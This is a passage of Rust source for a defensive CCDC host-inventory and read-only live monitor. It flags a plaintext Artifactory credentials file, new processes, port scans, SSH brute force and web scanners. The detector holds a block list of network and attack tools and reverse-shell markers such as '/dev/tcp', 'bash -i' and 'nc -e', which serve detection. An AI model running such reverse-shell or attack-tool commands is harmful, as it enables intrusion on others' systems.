    // Bootstrap admin credentials file stores the admin password in plaintext.
    let mut boot = Vec::new();
    if util::read_file(
        "/opt/jfrog/artifactory/var/bootstrap/artifactory/etc/security/bootstrap.creds",
    )
    .is_some()
    {
        boot.push(
            "/opt/jfrog/artifactory/var/bootstrap/artifactory/etc/security/bootstrap.creds"
                .to_string(),
        );
    }
    for p in util::find_files("/opt/jfrog", "bootstrap.creds", 7) {
        boot.push(p);
    }
    boot.dedup();
    for path in boot {
        out.push(
            Finding::new(
                Severity::High,
                "apps",
                "Artifactory bootstrap admin creds file (plaintext)",
                path.clone(),
            )
            .with_fix(
                "Remove bootstrap.creds after first boot; it holds the admin password in cleartext"
                    .to_string(),
            ),
        );
    }
}
```

## `src/watch/mod.rs`

```rust
//! `ccdc-inv monitor`: a read-only live monitor that complements the one-shot
//! inventory. Each tick it diffs a fast state snapshot against the previous one
//! (new users / ports / cron / SUID / app config) and runs live detectors for
//! suspicious processes, port scans, SSH brute force, and web scanners. New
//! alerts stream to the terminal and are appended as JSON lines to a log file.
//!
//! It never changes the system: detect-and-alert only.
//!
//! Caller: `main::main` dispatches the `monitor` subcommand here.

mod conns;
mod logs;
mod procs;
mod snapshot;

use crate::checks::Ctx;
use crate::model::{sort_findings, Finding, HostInfo};
use crate::osdetect;
use crate::util;
use std::collections::{HashMap, HashSet};
use std::io::Write;
use std::process::ExitCode;
use std::time::Duration;

const DEFAULT_INTERVAL: u64 = 15;
const DEFAULT_COOLDOWN: u64 = 600;

pub fn run(args: &[String]) -> ExitCode {
    let mut interval = DEFAULT_INTERVAL;
    let mut cooldown = DEFAULT_COOLDOWN;
    let mut log_path: Option<String> = None;
    let mut no_log = false;
    let mut once = false;
    let mut color = std::io::IsTerminal::is_terminal(&std::io::stdout());

    let mut i = 0;
    while i < args.len() {
        match args[i].as_str() {
            "-i" | "--interval" => {
                i += 1;
                match args.get(i).and_then(|s| s.parse::<u64>().ok()) {
                    Some(n) if n > 0 => interval = n,
                    _ => {
                        eprintln!("--interval needs a positive number of seconds");
                        return ExitCode::from(2);
                    }
                }
            }
            "--cooldown" => {
                i += 1;
                match args.get(i).and_then(|s| s.parse::<u64>().ok()) {
                    Some(n) => cooldown = n,
                    _ => {
                        eprintln!("--cooldown needs a number of seconds");
                        return ExitCode::from(2);
                    }
                }
            }
            "--log" => {
                i += 1;
                match args.get(i) {
                    Some(p) => log_path = Some(p.clone()),
                    None => {
                        eprintln!("--log needs a file path");
                        return ExitCode::from(2);
                    }
                }
            }
            "--no-log" => no_log = true,
            "--once" => once = true,
            "--no-color" => color = false,
            "--color" => color = true,
            other => {
                eprintln!("unknown monitor argument: {}", other);
                return ExitCode::from(2);
            }
        }
        i += 1;
    }

    let (host, family) = osdetect::detect();
    let ctx = Ctx {
        family,
        is_root: host.running_as_root,
        // Integrity scan is not part of a monitor tick; keep this small.
        integrity_timeout: Duration::from_secs(5),
    };

    // Open the JSON-lines log (append) unless disabled.
    let mut log_file: Option<std::fs::File> = None;
    let mut log_name = String::new();
    if !no_log {
        let path =
            log_path.unwrap_or_else(|| format!("ccdc-monitor_{}.jsonl", sanitize(&host.hostname)));
        match std::fs::OpenOptions::new().create(true).append(true).open(&path) {
            Ok(f) => {
                log_file = Some(f);
                log_name = path;
            }
            Err(e) => eprintln!("could not open log file {}: {} (continuing without it)", path, e),
        }
    }

    let conn_probe = conns::ConnState::new();
    print_banner(&host, interval, color, if no_log { None } else { Some(&log_name) }, conn_probe.conntrack);

    let mut prev_keys: Option<HashSet<String>> = None;
    let mut procstate = procs::ProcState::new();
    let mut connstate = conn_probe;
    let mut logstate = logs::LogState::new();
    let mut seen: HashMap<String, u64> = HashMap::new();

    loop {
        let baseline = prev_keys.is_none();
        let mut events: Vec<Finding> = Vec::new();

        // 1. Snapshot delta.
        let snap = snapshot::collect(&ctx);
        let keys: HashSet<String> = snap.iter().map(|f| f.key()).collect();
        if let Some(prev) = &prev_keys {
            for f in &snap {
                if !prev.contains(&f.key()) {
                    let mut e = f.clone();
                    e.title = format!("NEW: {}", e.title);
                    events.push(e);
                }
            }
        }
        prev_keys = Some(keys);

        // 2. Live detectors.
        procs::scan(&mut procstate, baseline, &mut events);
        conns::scan(&mut connstate, baseline, &mut events);
        logs::scan(&mut logstate, baseline, family, &mut events);

        // 3. Emit.
        if baseline {
            println!(
                "[{}] baseline established ({} state items). Watching every {}s; Ctrl-C to stop.",
                util::fmt_unix(util::now_unix()),
                snap.len(),
                interval
            );
        } else {
            sort_findings(&mut events);
            let now = util::now_unix();
            for e in &events {
                let key = e.key();
                if let Some(last) = seen.get(&key) {
                    if now.saturating_sub(*last) < cooldown {
                        continue; // still within the re-alert cooldown
                    }
                }
                seen.insert(key, now);
                emit(e, now, color, log_file.as_mut());
            }
        }

        if once && !baseline {
            break;
        }
        std::thread::sleep(Duration::from_secs(interval));
    }

    ExitCode::SUCCESS
}

/// One alert -> terminal line + (optional) JSON line in the log.
fn emit(f: &Finding, now: u64, color: bool, log: Option<&mut std::fs::File>) {
    let reset = if color { "\x1b[0m" } else { "" };
    let dim = if color { "\x1b[2m" } else { "" };
    let col = if color { f.severity.color() } else { "" };
    let when = util::fmt_unix(now);
    println!(
        "{}{}{} {}[{:^8}]{} {}",
        dim,
        &when[11..19], // HH:MM:SS
        reset,
        col,
        f.severity.label(),
        reset,
        f.title
    );
    if !f.detail.is_empty() {
        println!("         {}", f.detail);
    }
    if let Some(file) = log {
        let ev = LogEvent {
            ts: now,
            time: when,
            severity: f.severity.label(),
            category: &f.category,
            title: &f.title,
            detail: &f.detail,
        };
        if let Ok(mut line) = serde_json::to_string(&ev) {
            line.push('\n');
            let _ = file.write_all(line.as_bytes());
            let _ = file.flush();
        }
    }
}

#[derive(serde::Serialize)]
struct LogEvent<'a> {
    ts: u64,
    time: String,
    severity: &'a str,
    category: &'a str,
    title: &'a str,
    detail: &'a str,
}

fn print_banner(host: &HostInfo, interval: u64, color: bool, log: Option<&String>, conntrack: bool) {
    let bold = if color { "\x1b[1m" } else { "" };
    let dim = if color { "\x1b[2m" } else { "" };
    let reset = if color { "\x1b[0m" } else { "" };
    println!("{}== ccdc-inv monitor =={}", bold, reset);
    println!("Host:    {} ({})", host.hostname, host.os_pretty);
    println!(
        "Root:    {}",
        if host.running_as_root { "yes" } else { "NO — some detectors limited; re-run with sudo" }
    );
    println!("Every:   {}s", interval);
    match log {
        Some(p) => println!("Log:     {}", p),
        None => println!("Log:     (disabled)"),
    }
    if !conntrack {
        println!(
            "{}note: /proc/net/nf_conntrack absent — half-open SYN scans may be missed; \
             port-scan detection still works on completed connections.{}",
            dim, reset
        );
    }
    println!();
}

fn sanitize(s: &str) -> String {
    s.chars()
        .map(|c| if c.is_ascii_alphanumeric() || c == '-' || c == '_' { c } else { '_' })
        .collect()
}
```

## `src/watch/snapshot.rs`

```rust
//! Fast point-in-time snapshot for the monitor loop. Reuses the inventory
//! checks that detect *state* (users, accounts, ports, services, persistence,
//! schedule, config, settings, apps) but skips the slow package-integrity scan and the `system` facts
//! (uptime changes every tick and would be pure noise).
//!
//! Caller: `watch::mod` diffs successive snapshots to find NEW findings.

use crate::checks::{self, Ctx};
use crate::model::Finding;

/// Collect the delta-relevant findings once.
pub fn collect(ctx: &Ctx) -> Vec<Finding> {
    let mut f = Vec::new();
    checks::users::run(ctx, &mut f);
    checks::accounts::run(ctx, &mut f);
    checks::ports::run(ctx, &mut f);
    checks::services::run(ctx, &mut f);
    checks::persistence::run(ctx, &mut f);
    checks::schedule::run(ctx, &mut f);
    checks::config::run(ctx, &mut f);
    checks::settings::run(ctx, &mut f);
    checks::apps::run(ctx, &mut f);
    f
}
```

## `src/watch/procs.rs`

```rust
//! Process-delta detector for the monitor. Each tick it compares the current
//! set of PIDs against the previous tick and flags any NEW process whose
//! name / command line / executable path looks like an attacker tool (netcat,
//! nmap, a reverse shell, a binary running out of /tmp, etc). Read-only: it
//! only reads /proc.
//!
//! Caller: `watch::mod` loop.

use crate::model::{Finding, Severity};
use crate::util;
use std::collections::HashSet;

pub struct ProcState {
    known: HashSet<u32>,
}

impl ProcState {
    pub fn new() -> Self {
        ProcState { known: HashSet::new() }
    }
}

/// Programs that have essentially no business starting on a locked-down box.
const BAD_NAMES: &[&str] = &[
    "nc", "ncat", "netcat", "socat", "nmap", "masscan", "zmap", "hydra",
    "medusa", "chisel", "ligolo", "telnet",
];

/// Markers of an interactive reverse/bind shell in a command line.
const SHELL_MARKERS: &[&str] = &[
    "/dev/tcp", "/dev/udp", "bash -i", "sh -i", "mkfifo", "nc -e", "ncat -e",
    "socat exec", "python -c 'import socket", "python3 -c 'import socket",
    "perl -e", "ruby -rsocket", "bash >&", "sh >&",
];

/// Directories a legitimate daemon almost never executes from.
const TEMP_DIRS: &[&str] = &["/tmp/", "/dev/shm/", "/var/tmp/"];

fn basename(p: &str) -> &str {
    p.rsplit('/').next().unwrap_or(p)
}

/// Decide whether a new process is suspicious. Returns (severity, reason).
fn classify(comm: &str, cmdline: &str, exe: &str) -> Option<(Severity, String)> {
    // Binary executing out of a world-writable / temp location.
    for dir in TEMP_DIRS {
        if exe.starts_with(dir) {
            return Some((Severity::High, format!("executable under {}", dir.trim_end_matches('/'))));
        }
    }
    // Reverse / bind-shell command lines.
    let cl = cmdline.to_lowercase();
    for m in SHELL_MARKERS {
        if cl.contains(m) {
            return Some((Severity::Critical, format!("reverse/bind-shell pattern '{}'", m)));
        }
    }
    // Known attacker tools by name (exe basename or comm).
    let name = {
        let b = basename(exe);
        if b.is_empty() { comm } else { b }
    };
    for b in BAD_NAMES {
        if name == *b || comm == *b {
            return Some((Severity::High, format!("attacker/recon tool '{}'", b)));
        }
    }
    None
}

/// Scan /proc for processes new since the last tick. On the `baseline` pass it
/// only records the current PIDs (so pre-existing processes never alert).
pub fn scan(state: &mut ProcState, baseline: bool, out: &mut Vec<Finding>) {
    let mut current = HashSet::with_capacity(state.known.len() + 16);
    for name in util::list_dir("/proc") {
        let Ok(pid) = name.parse::<u32>() else { continue };
        current.insert(pid);
        if state.known.contains(&pid) || baseline {
            continue;
        }
        let comm = util::read_file(format!("/proc/{}/comm", pid))
            .map(|s| s.trim().to_string())
            .unwrap_or_default();
        let cmdline = util::read_file(format!("/proc/{}/cmdline", pid))
            .map(|s| s.replace('\0', " ").trim().to_string())
            .unwrap_or_default();
        let exe = std::fs::read_link(format!("/proc/{}/exe", pid))
            .map(|p| p.to_string_lossy().into_owned())
            .unwrap_or_default();
        if comm.is_empty() && cmdline.is_empty() {
            continue; // kernel thread, or process already gone
        }
        if let Some((sev, why)) = classify(&comm, &cmdline, &exe) {
            let shown = if cmdline.is_empty() { comm.clone() } else { cmdline.clone() };
            // Cap very long command lines so the alert stays readable.
            let shown: String = shown.chars().take(160).collect();
            out.push(Finding::new(
                sev,
                "watch/process",
                "Suspicious process started",
                format!("pid={} [{}] {}", pid, why, shown),
            ));
        }
    }
    state.known = current;
}
```

## `src/watch/conns.rs`

```rust
//! Connection sampling for the monitor: detects inbound port scans by counting
//! how many distinct local (service-range) ports a single remote address
//! touches within a short window. Reads /proc/net/{tcp,tcp6} and, when present,
//! /proc/net/nf_conntrack (to catch half-open SYN scans that never complete the
//! handshake). Read-only.
//!
//! Caller: `watch::mod` loop.

use crate::model::{Finding, Severity};
use crate::util;
use std::collections::{HashMap, HashSet};
use std::time::Duration;

/// A remote IP touching at least this many distinct local ports (within the
/// window) is treated as a scan. Chosen above the ~16 scored services a CCDC
/// scoring engine legitimately connects to, so normal scoring never trips it.
const SCAN_PORT_THRESHOLD: usize = 20;
/// Window over which distinct ports from one source accumulate.
const WINDOW_SECS: u64 = 30;
/// Local ports at/above this are ephemeral (our own outbound connections) and
/// are ignored as scan *targets*. Linux's default range starts at 32768.
const EPHEMERAL_FLOOR: u16 = 32768;
/// Number of rapid sub-samples per tick, and the gap between them.
const SUBSAMPLES: usize = 6;
const SUBSAMPLE_GAP_MS: u64 = 200;

pub struct ConnState {
    /// remote ip -> (distinct target ports seen, first_seen_unix)
    windows: HashMap<String, (HashSet<u16>, u64)>,
    /// Whether this box offers conntrack (affects half-open scan fidelity).
    pub conntrack: bool,
}

impl ConnState {
    pub fn new() -> Self {
        ConnState {
            windows: HashMap::new(),
            conntrack: util::exists("/proc/net/nf_conntrack"),
        }
    }
}

/// Parse an 8-hex-char little-endian IPv4 (as /proc stores it) to dotted-quad.
fn parse_hex_ipv4(h: &str) -> Option<String> {
    if h.len() != 8 {
        return None;
    }
    let b = |i: usize| u8::from_str_radix(&h[i..i + 2], 16).ok();
    Some(format!("{}.{}.{}.{}", b(6)?, b(4)?, b(2)?, b(0)?))
}

/// Add observations from a /proc/net/{tcp,tcp6} table into `obs`
/// (remote_ip -> set of local target ports). Skips LISTEN sockets and our own
/// outbound connections (local port in the ephemeral range).
fn sample_proc_net(text: &str, v6: bool, obs: &mut HashMap<String, HashSet<u16>>) {
    for line in text.lines().skip(1) {
        let f: Vec<&str> = line.split_whitespace().collect();
        if f.len() < 4 {
            continue;
        }
        if f[3] == "0A" {
            continue; // LISTEN: not an active connection
        }
        let Some((_lip, lport)) = f[1].split_once(':') else { continue };
        let Some((rip, _rport)) = f[2].split_once(':') else { continue };
        let Ok(local_port) = u16::from_str_radix(lport, 16) else { continue };
        if local_port == 0 || local_port >= EPHEMERAL_FLOOR {
            continue; // our own outbound, or unusable
        }
        let remote = if v6 {
            format!("[{}]", rip) // group v6 by raw hex; good enough to flag
        } else {
            match parse_hex_ipv4(rip) {
                Some(s) => s,
                None => continue,
            }
        };
        if remote == "0.0.0.0" {
            continue;
        }
        obs.entry(remote).or_default().insert(local_port);
    }
}

/// Parse /proc/net/nf_conntrack for tcp flows: `src=` is the remote initiator,
/// `dport=` the target port. Catches SYN scans that never establish.
fn sample_conntrack(text: &str, obs: &mut HashMap<String, HashSet<u16>>) {
    for line in text.lines() {
        if !line.contains("tcp") {
            continue;
        }
        let mut src = None;
        let mut dport = None;
        for tok in line.split_whitespace() {
            if let Some(v) = tok.strip_prefix("src=") {
                if src.is_none() {
                    src = Some(v.to_string());
                }
            } else if let Some(v) = tok.strip_prefix("dport=") {
                if dport.is_none() {
                    dport = v.parse::<u16>().ok();
                }
            }
        }
        if let (Some(s), Some(p)) = (src, dport) {
            if p > 0 && p < EPHEMERAL_FLOOR && !s.contains(':') {
                obs.entry(s).or_default().insert(p);
            }
        }
    }
}

/// Take one full observation (both tables + conntrack).
fn observe(obs: &mut HashMap<String, HashSet<u16>>) {
    if let Some(t) = util::read_file("/proc/net/tcp") {
        sample_proc_net(&t, false, obs);
    }
    if let Some(t) = util::read_file("/proc/net/tcp6") {
        sample_proc_net(&t, true, obs);
    }
    if let Some(t) = util::read_file("/proc/net/nf_conntrack") {
        sample_conntrack(&t, obs);
    }
}

pub fn scan(state: &mut ConnState, baseline: bool, out: &mut Vec<Finding>) {
    let now = util::now_unix();
    // Rapid sub-samples so a fast scan happening between ticks is still seen.
    let mut obs: HashMap<String, HashSet<u16>> = HashMap::new();
    for i in 0..SUBSAMPLES {
        observe(&mut obs);
        if i + 1 < SUBSAMPLES {
            std::thread::sleep(Duration::from_millis(SUBSAMPLE_GAP_MS));
        }
    }
    // Fold into the rolling per-source window.
    for (ip, ports) in obs {
        let e = state.windows.entry(ip).or_insert_with(|| (HashSet::new(), now));
        e.0.extend(ports);
    }
    // Drop sources whose window has aged out.
    state.windows.retain(|_, (_, first)| now.saturating_sub(*first) <= WINDOW_SECS);

    if baseline {
        return;
    }
    for (ip, (ports, _)) in state.windows.iter() {
        if ports.len() >= SCAN_PORT_THRESHOLD {
            // Detail is stable per source IP (no changing count) so the
            // monitor's cooldown can suppress repeats of the same scan.
            out.push(
                Finding::new(
                    Severity::High,
                    "watch/scan",
                    "Possible port scan",
                    format!(
                        "remote {} probed {}+ distinct local ports within {}s",
                        ip, SCAN_PORT_THRESHOLD, WINDOW_SECS
                    ),
                )
                .with_fix(
                    "Confirm the source is authorized; if it is red team, expect follow-on \
                     exploitation. Block the IP at the firewall if it is not a teammate."
                        .to_string(),
                ),
            );
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    // Build a /proc/net/tcp body line. local/remote are "HEXIP:HEXPORT".
    fn row(idx: usize, local: &str, remote: &str, st: &str) -> String {
        format!(
            "  {}: {} {} {} 00000000:00000000 00:00000000 00000000  1000        0 12345 1 0000 0",
            idx, local, remote, st
        )
    }

    #[test]
    fn flags_many_ports_from_one_source() {
        // Remote 10.0.0.9 (hex LE = 0900000A) hits 25 distinct local ports.
        let mut body = String::from(
            "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n",
        );
        for p in 1u16..=25 {
            let local = format!("0100007F:{:04X}", p); // 127.0.0.1:p
            body.push_str(&row(p as usize, &local, "0900000A:D431", "01"));
            body.push('\n');
        }
        let mut obs = HashMap::new();
        sample_proc_net(&body, false, &mut obs);
        assert_eq!(obs.get("10.0.0.9").map(|s| s.len()), Some(25));
    }

    #[test]
    fn ignores_listen_and_ephemeral() {
        let mut body = String::from("header\n");
        // A LISTEN socket (st 0A) must be ignored.
        body.push_str(&row(1, "0100007F:0050", "00000000:0000", "0A"));
        body.push('\n');
        // Our own outbound: local port ephemeral (0x8100 = 33024) -> ignored.
        body.push_str(&row(2, "0100007F:8100", "0900000A:01BB", "01"));
        body.push('\n');
        let mut obs = HashMap::new();
        sample_proc_net(&body, false, &mut obs);
        assert!(obs.is_empty());
    }

    #[test]
    fn conntrack_picks_up_half_open() {
        let mut body = String::new();
        for p in 1..=22 {
            body.push_str(&format!(
                "ipv4 2 tcp 6 59 SYN_SENT src=10.0.0.9 dst=10.0.0.1 sport=40000 dport={} [UNREPLIED] src=10.0.0.1 dst=10.0.0.9 sport={} dport=40000 mark=0 use=1\n",
                p, p
            ));
        }
        let mut obs = HashMap::new();
        sample_conntrack(&body, &mut obs);
        assert_eq!(obs.get("10.0.0.9").map(|s| s.len()), Some(22));
    }
}
```

## `src/watch/logs.rs`

```rust
//! Log tailing for the monitor. Remembers a byte offset per log file and, each
//! tick, parses only the newly-appended lines for: SSH brute force (many failed
//! auths from one source IP), SSH logins accepted from a new source IP, and web
//! scanners (known scanner User-Agents or 4xx bursts). Read-only.
//!
//! Caller: `watch::mod` loop.

use crate::model::{Finding, Severity};
use crate::osdetect::Family;
use crate::util;
use std::collections::{HashMap, HashSet};

/// SSH / auth logs across the distros we target (read whichever exist).
const AUTH_LOGS: &[&str] = &["/var/log/auth.log", "/var/log/secure", "/var/log/messages"];
/// Common web-server access logs.
const WEB_LOGS: &[&str] = &[
    "/var/log/nginx/access.log",
    "/var/log/apache2/access.log",
    "/var/log/httpd/access_log",
    "/var/log/apache2/other_vhosts_access.log",
];
/// Substrings that mark a well-known scanner in a User-Agent.
const SCANNER_UAS: &[&str] = &[
    "nmap", "nikto", "sqlmap", "gobuster", "dirbuster", "dirb", "masscan",
    "nuclei", "wpscan", "feroxbuster", "zgrab", "acunetix", "nessus",
];
/// Failed SSH auths from one IP within the window to call it brute force.
const FAIL_THRESHOLD: usize = 8;
/// 4xx responses from one IP within the window to call it a web dir-scan.
const WEB_4XX_THRESHOLD: usize = 25;
const WINDOW_SECS: u64 = 120;
/// Never read more than this many new bytes from one file per tick.
const MAX_READ: u64 = 4 * 1024 * 1024;

pub struct LogState {
    offsets: HashMap<String, u64>,
    ssh_fails: HashMap<String, Vec<u64>>,
    web_4xx: HashMap<String, Vec<u64>>,
    known_login_ips: HashSet<String>,
}

impl LogState {
    pub fn new() -> Self {
        LogState {
            offsets: HashMap::new(),
            ssh_fails: HashMap::new(),
            web_4xx: HashMap::new(),
            known_login_ips: HashSet::new(),
        }
    }
}

/// Read bytes appended to `path` since the last offset. Handles truncation /
/// rotation by resetting when the file shrank. Returns None if unreadable.
fn read_new(path: &str, offsets: &mut HashMap<String, u64>) -> Option<String> {
    use std::io::{Read, Seek, SeekFrom};
    let meta = std::fs::metadata(path).ok()?;
    let size = meta.len();
    let prev = *offsets.get(path).unwrap_or(&0);
    let start = if size < prev { 0 } else { prev };
    let mut fh = std::fs::File::open(path).ok()?;
    fh.seek(SeekFrom::Start(start)).ok()?;
    let mut buf = Vec::new();
    fh.take(MAX_READ).read_to_end(&mut buf).ok()?;
    offsets.insert(path.to_string(), start + buf.len() as u64);
    Some(String::from_utf8_lossy(&buf).into_owned())
}

/// First IPv4 found in a string, else None.
fn find_ipv4(s: &str) -> Option<String> {
    for tok in s.split(|c: char| !(c.is_ascii_digit() || c == '.')) {
        if is_ipv4(tok) {
            return Some(tok.to_string());
        }
    }
    None
}

fn is_ipv4(t: &str) -> bool {
    let parts: Vec<&str> = t.split('.').collect();
    parts.len() == 4
        && parts.iter().all(|p| !p.is_empty() && p.len() <= 3 && p.parse::<u8>().is_ok())
}

/// HTTP status code from a common/combined-log-format line.
fn http_status(line: &str) -> Option<u16> {
    let parts: Vec<&str> = line.split('"').collect();
    if parts.len() < 3 {
        return None;
    }
    parts[2].trim().split_whitespace().next()?.parse::<u16>().ok()
}

fn prune(map: &mut HashMap<String, Vec<u64>>, now: u64) {
    for v in map.values_mut() {
        v.retain(|t| now.saturating_sub(*t) <= WINDOW_SECS);
    }
    map.retain(|_, v| !v.is_empty());
}

pub fn scan(state: &mut LogState, baseline: bool, _family: Family, out: &mut Vec<Finding>) {
    let now = util::now_unix();

    // On the baseline pass, set offsets to EOF so history is not replayed.
    if baseline {
        for p in AUTH_LOGS.iter().chain(WEB_LOGS.iter()) {
            if let Ok(meta) = std::fs::metadata(p) {
                state.offsets.insert((*p).to_string(), meta.len());
            }
        }
        return;
    }

    // --- auth logs: brute force + accepted-from-new-ip ---
    for p in AUTH_LOGS {
        let Some(text) = read_new(p, &mut state.offsets) else { continue };
        for line in text.lines() {
            let lower = line.to_lowercase();
            let is_fail = lower.contains("failed password")
                || lower.contains("invalid user")
                || lower.contains("authentication failure")
                || lower.contains("failed publickey");
            let is_ok = lower.contains("accepted password")
                || lower.contains("accepted publickey")
                || lower.contains("accepted keyboard-interactive");
            if is_fail {
                if let Some(ip) = find_ipv4(line) {
                    state.ssh_fails.entry(ip).or_default().push(now);
                }
            } else if is_ok {
                if let Some(ip) = find_ipv4(line) {
                    if state.known_login_ips.insert(ip.clone()) {
                        out.push(Finding::new(
                            Severity::Medium,
                            "watch/login",
                            "SSH login from a new source IP",
                            format!("accepted SSH login from {}", ip),
                        ));
                    }
                }
            }
        }
    }
    prune(&mut state.ssh_fails, now);
    for (ip, hits) in state.ssh_fails.iter() {
        if hits.len() >= FAIL_THRESHOLD {
            out.push(
                Finding::new(
                    Severity::High,
                    "watch/scan",
                    "SSH brute-force attempt",
                    format!("{}+ failed SSH auths from {} within {}s", FAIL_THRESHOLD, ip, WINDOW_SECS),
                )
                .with_fix("Block the source IP at the firewall if it is not a teammate".to_string()),
            );
        }
    }

    // --- web logs: scanner UAs + 4xx bursts ---
    for p in WEB_LOGS {
        let Some(text) = read_new(p, &mut state.offsets) else { continue };
        for line in text.lines() {
            let lower = line.to_lowercase();
            let ip = find_ipv4(line).unwrap_or_else(|| "?".to_string());
            for ua in SCANNER_UAS {
                if lower.contains(ua) {
                    out.push(Finding::new(
                        Severity::High,
                        "watch/scan",
                        "Web scanner signature in access log",
                        format!("scanner '{}' from {}", ua, ip),
                    ));
                    break;
                }
            }
            if let Some(status) = http_status(line) {
                if (400..500).contains(&status) && ip != "?" {
                    state.web_4xx.entry(ip.clone()).or_default().push(now);
                }
            }
        }
    }
    prune(&mut state.web_4xx, now);
    for (ip, hits) in state.web_4xx.iter() {
        if hits.len() >= WEB_4XX_THRESHOLD {
            out.push(Finding::new(
                Severity::Medium,
                "watch/scan",
                "Web directory scan (4xx burst)",
                format!("{}+ 4xx responses to {} within {}s", WEB_4XX_THRESHOLD, ip, WINDOW_SECS),
            ));
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn extracts_ip_from_sshd_line() {
        let l = "Dec 22 10:00:00 host sshd[123]: Failed password for root from 10.66.66.66 port 2222 ssh2";
        assert_eq!(find_ipv4(l).as_deref(), Some("10.66.66.66"));
    }

    #[test]
    fn parses_http_status() {
        let l = r#"10.0.0.5 - - [22/Dec/2026:10:00:00 +0000] "GET /admin HTTP/1.1" 404 512 "-" "Mozilla""#;
        assert_eq!(http_status(l), Some(404));
    }

    #[test]
    fn rejects_bad_octet() {
        assert!(!is_ipv4("999.1.1.1"));
        assert!(is_ipv4("192.168.1.1"));
    }
}
```

## `examples/tlisten.rs`

```rust
//! Test helper only (not part of the shipped tool): bind TCP ports so the
//! port-detection check has something to find inside minimal test containers.
//! Usage: tlisten 12345 2222 ...  (binds each, then sleeps forever)

use std::net::TcpListener;

fn main() {
    let ports: Vec<u16> = std::env::args()
        .skip(1)
        .filter_map(|a| a.parse().ok())
        .collect();
    let ports = if ports.is_empty() { vec![12345u16] } else { ports };
    let mut held = Vec::new();
    for p in ports {
        match TcpListener::bind(("0.0.0.0", p)) {
            Ok(l) => {
                println!("listening on {}", p);
                held.push(l);
            }
            Err(e) => eprintln!("bind {} failed: {}", p, e),
        }
    }
    // Keep the sockets open.
    loop {
        std::thread::sleep(std::time::Duration::from_secs(3600));
    }
}
```

## `examples/tconnect.rs`

```rust
//! Test helper only (not part of the shipped tool): open TCP connections to
//! many ports on a host and hold them open, so the monitor's port-scan
//! heuristic has a live socket table (one remote -> many local ports) to read.
//! Usage: tconnect <host> <port> [port...]

use std::net::TcpStream;
use std::time::Duration;

fn main() {
    let mut a = std::env::args().skip(1);
    let host = a.next().unwrap_or_else(|| "127.0.0.1".to_string());
    let ports: Vec<u16> = a.filter_map(|p| p.parse().ok()).collect();
    let mut held = Vec::new();
    for p in ports {
        match TcpStream::connect((host.as_str(), p)) {
            Ok(s) => {
                let _ = s.set_nodelay(true);
                held.push(s);
            }
            Err(e) => eprintln!("connect {} failed: {}", p, e),
        }
    }
    eprintln!("holding {} connections", held.len());
    loop {
        std::thread::sleep(Duration::from_secs(3600));
    }
}
```

